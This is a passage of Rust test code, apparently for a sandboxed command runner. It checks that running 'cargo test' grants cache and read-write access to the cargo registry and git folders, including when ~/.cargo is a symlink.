async fn a_cargo_home_without_a_registry_gets_the_project_s() {
    let mut w = runnable(ECHO_OPTIONS, RunGate::default());
    let cargo = w.home.join(".cargo");
    std::fs::create_dir_all(cargo.join("bin")).unwrap();
    std::fs::copy(w.base().join("cargo/bin/cargo"), cargo.join("bin/cargo")).unwrap();
    let (home, path) = (
        w.home.clone(),
        format!("{}/bin:/usr/bin:/bin", cargo.display()),
    );
    Arc::get_mut(&mut w.host).unwrap().exec.read = Arc::new(move |name| match name {
        "PATH" => Some(OsString::from(&path)),
        "HOME" => Some(home.clone().into()),
        _ => None,
    });
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    for name in ["registry", "git"] {
        let at = cargo.join(name);
        let onto = format!("option --cache-onto\noption {}\n", at.display());
        assert!(out.text.contains(&onto), "{name}: {}", out.text);
        let grant = format!("option --rw\noption {}\n", at.display());
        assert!(out.text.contains(&grant), "{name}: {}", out.text);
        assert!(!at.exists(), "nothing is made in the home");
    }
}

// `~/.cargo` kept elsewhere: what is missing in it is made where it really is.
#[tokio::test]
async fn a_linked_cargo_home_gets_the_project_s_folders_at_its_real_path() {
    let mut w = runnable(ECHO_OPTIONS, RunGate::default());
    let real = w.home.join("data/cargo");
    std::fs::create_dir_all(real.join("bin")).unwrap();
    std::fs::copy(w.base().join("cargo/bin/cargo"), real.join("bin/cargo")).unwrap();
    std::os::unix::fs::symlink("data/cargo", w.home.join(".cargo")).unwrap();
    let path = format!("{}/.cargo/bin:/usr/bin:/bin", w.home.display());
    let home = w.home.clone();
    Arc::get_mut(&mut w.host).unwrap().exec.read = Arc::new(move |name| match name {
        "PATH" => Some(OsString::from(&path)),
        "HOME" => Some(home.clone().into()),
        _ => None,
    });
    let (out, _) = w.run(command("cargo", &["test"], None)).await;
    for name in ["registry", "git"] {
        let onto = format!(
            "option --cache-onto\noption {}\n",
            real.join(name).display()
        );
        assert!(out.text.contains(&onto), "{name}: {}", out.text);
    }
}
